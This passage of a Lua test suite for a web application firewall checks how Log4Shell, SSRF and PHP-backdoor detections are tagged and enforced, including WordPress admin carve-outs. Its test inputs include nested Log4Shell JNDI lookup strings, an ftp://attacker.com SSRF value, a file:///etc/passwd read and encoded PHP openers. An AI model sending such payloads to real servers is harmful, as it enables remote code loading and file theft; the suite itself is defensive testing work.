    for _ = 1, depth do inner = "${env:a:-" .. inner .. "}" end
    return "x=${" .. inner .. "ndi:ldap://e/a}"
  end
  local _, r7, _, a7 = waf.check(fresh_ctx({ args = nest(7) }))
  check(r7 == "WAF_CVE:LOG4SHELL:RESOLVED" and a7 == "challenge_v2", "74b: 7 deep resolves (got " .. tostring(r7) .. " " .. tostring(a7) .. ")")
  local _, r9, _, a9 = waf.check(fresh_ctx({ args = nest(9) }))
  check(r9 == "WAF_CVE:LOG4SHELL:DEEP" and a9 == "challenge_v2", "74b: 9 deep — DEEP challenge_v2 (got " .. tostring(r9) .. " " .. tostring(a9) .. ")")
  -- Many flat lookups (a long template) are not deep.
  local _, rf, _, af = waf.check(fresh_ctx({ args = "x=" .. ("${env:a} "):rep(50) }))
  check(rf == "WAF_CVE:LOG4SHELL:ENV" and af == "logonly", "74b: 50 flat lookups — ENV logonly (got " .. tostring(rf) .. " " .. tostring(af) .. ")")

  -- A weak tag elsewhere in the request must not mask a strong one.
  local mixed = {
    { args = "q=${date:yyyy}", headers = { ["x-api-version"] = "${jndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { headers = { ["referer"] = "${date:x}", ["x-api-version"] = "${jndi:ldap://e/a}",
                  ["x-b"] = "${env:A}", ["x-c"] = "${base64:Zm9v}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { args = "a=${${x}}&b=${upper:J}ndi:ldap://e/a", want = "WAF_CVE:LOG4SHELL:UPPER" },
  }
  for i, c in ipairs(mixed) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/mixed " .. i .. ": " .. c.want .. " (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end

  -- Template-shaped tags: recorded, never enforced.
  local held = {
    { args = "tpl=`${${item}.name}`",   tag = "NESTED" },
    { args = "x=${env:HOME}",           tag = "ENV"    },
    { args = "x=${sys:user.home}",      tag = "SYS"    },
    { args = "x=${main:0}",             tag = "MAIN"   },
    { args = "x=${date:yyyy-MM-dd}",    tag = "DATE"   },
    { args = "x=${base64:Zm9v}",        tag = "BASE64" },
  }
  for _, c in ipairs(held) do
    local h, r, _, a, _, id = waf.check(fresh_ctx({ args = c.args }))
    check(h == true and id == 328,                               "74b/" .. c.tag .. ": still recorded")
    check(r == "WAF_CVE:LOG4SHELL:" .. c.tag,                    "74b/" .. c.tag .. ": tag (got " .. tostring(r) .. ")")
    check(a == "logonly",                                        "74b/" .. c.tag .. ": logonly at challenge_v2 (got " .. tostring(a) .. ")")
  end
  local _, rh, _, ah = waf.check(fresh_ctx({ headers = { ["x-a"] = "${date:}" } }))
  check(rh == "WAF_CVE:LOG4SHELL:DATE:HDR:x-a" and ah == "logonly", "74b: DATE header — logonly (got " .. tostring(rh) .. " " .. tostring(ah) .. ")")
end

-- ── Test 77d: rule_ssrf — SSRF_FTP suppressed on /wp-admin/ ---------------
-- Real Greek admins using WP All Import (pmxi-*) plugins were challenged
-- because the plugin stores ftp:// URLs in its options table. The carve
-- suppresses only the SSRF_FTP tag on /wp-admin/* paths; other SSRF tags
-- (FILE, GOPHER, DICT, LDAP, etc.) still fire because no benign WP plugin
-- stores those schemes as plugin state.
do
  disable_all_rules()
  waf.set_rule("rule_ssrf", "logonly")

  -- SSRF_FTP on /wp-admin/ — must NOT fire.
  local hit = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=pmxi-admin-manage&id=11&action=options&import_from=ftp://example.com/data.csv",
  }))
  check(hit == false, "77d: ssrf — SSRF_FTP on /wp-admin/ must NOT fire")

  -- SSRF_FTP on a public path — must still fire.
  local hit2, reason2 = waf.check(fresh_ctx({
    uri  = "/page",
    args = "url=ftp://attacker.com/x",
  }))
  check(hit2 == true,                            "77d: ssrf — SSRF_FTP on public path must still fire")
  check(reason2 == "WAF_SSRF:SSRF_FTP",          "77d: ssrf — exact tag SSRF_FTP (got " .. tostring(reason2) .. ")")

  -- SSRF_FILE on /wp-admin/ — must still fire (only SSRF_FTP is carved out).
  local hit3, reason3 = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=foo&path=file:///etc/passwd",
  }))
  check(hit3 == true,                            "77d: ssrf — SSRF_FILE on /wp-admin/ must still fire")
  check(reason3 == "WAF_SSRF:SSRF_FILE",         "77d: ssrf — exact tag SSRF_FILE (got " .. tostring(reason3) .. ")")
end

-- ── Test 77e: rule_php_encoded_opener — /wp-admin/ carve-out (F11 split) ---
-- WPCode / Code Snippets / Insert PHP Code Snippet plugins save admin-authored
-- PHP snippets via /wp-admin/admin-ajax.php; the plugin JS base64-encodes the
-- snippet, so a LEGIT save carries `PD9waHA…` (438). The old carve-out
-- suppressed both openers on ALL /wp-admin/. But admin-ajax.php / admin-post.php
-- are reachable PRE-auth (nopriv actions), so audit F11 keeps 438 VISIBLE there
-- at LOGONLY (detect-only, no enforcement — the edge can't tell a WPCode save
-- from a nopriv attack). 437 stays suppressed; authenticated /wp-admin/ keeps
-- both carved out; non-/wp-admin/ still enforces at the configured tier.
local function opener_ctx(uri, body)
  return fresh_ctx({
    uri = uri, method = "POST", body = body,
    headers = { ["content-type"] = "application/x-www-form-urlencoded" },
  })
end
local B64 = "PD9waHAgZWNobyAnaGVsbG8nOw=="          -- base64 "<?php echo 'hello';" -> 438
local URLENC = "code=%3C%3Fphp%20echo%20'x'%3B%20%3F%3E"  -- url-encoded "<?php" -> 437
do
  disable_all_rules()
  waf.set_rule("rule_php_encoded_opener_b64", "challenge")  -- global tier for 438
  waf.set_rule("rule_php_encoded_opener", "challenge")      -- global tier for 437

  -- 438 base64 on the PRE-AUTH admin-ajax.php / admin-post.php surface: recorded
  -- but DOWNGRADED to logonly (no challenge/block) during the F11 burn-in.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    local hit, reason, _ttl, action = waf.check(opener_ctx(uri, "snippet=" .. B64))
    check(hit == true,                             "77e: 438 recorded on pre-auth " .. uri)
    check(action == "logonly",                     "77e: 438 is logonly (not challenge) on pre-auth " .. uri)
    check(reason == "WAF_BACKDOOR:B64_PHP_OPENER",  "77e: 438 tag on " .. uri)
  end

  -- 437 (FP-prone url/entity form) stays fully suppressed on /wp-admin/,
  -- including the pre-auth endpoints — the legit WPCode-save FP fix holds.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    check(waf.check(opener_ctx(uri, URLENC)) == false,
          "77e: 437 stays suppressed on pre-auth " .. uri)
  end

  -- Authenticated /wp-admin/ (not a pre-auth endpoint) keeps 438 carved out.
  check(waf.check(opener_ctx("/wp-admin/options.php", "x=" .. B64)) == false,
        "77e: 438 suppressed on authenticated /wp-admin/options.php")

  -- Public (non-/wp-admin/) path still ENFORCES 438 at the configured tier.
  local hit2, reason2, _t2, action2 = waf.check(opener_ctx("/uploads/process.php", "file=" .. B64))
  check(hit2 == true,                                "77e: 438 on public path still fires")
  check(action2 == "challenge",                      "77e: 438 on public path enforces (challenge)")
  check(reason2 == "WAF_BACKDOOR:B64_PHP_OPENER",    "77e: exact tag (got " .. tostring(reason2) .. ")")
end

if fails > 0 then
  io.stderr:write(string.format("\n%d severity test(s) failed\n", fails))
  os.exit(1)
end
print("ok: cfm_waf severity-aggregation tests")
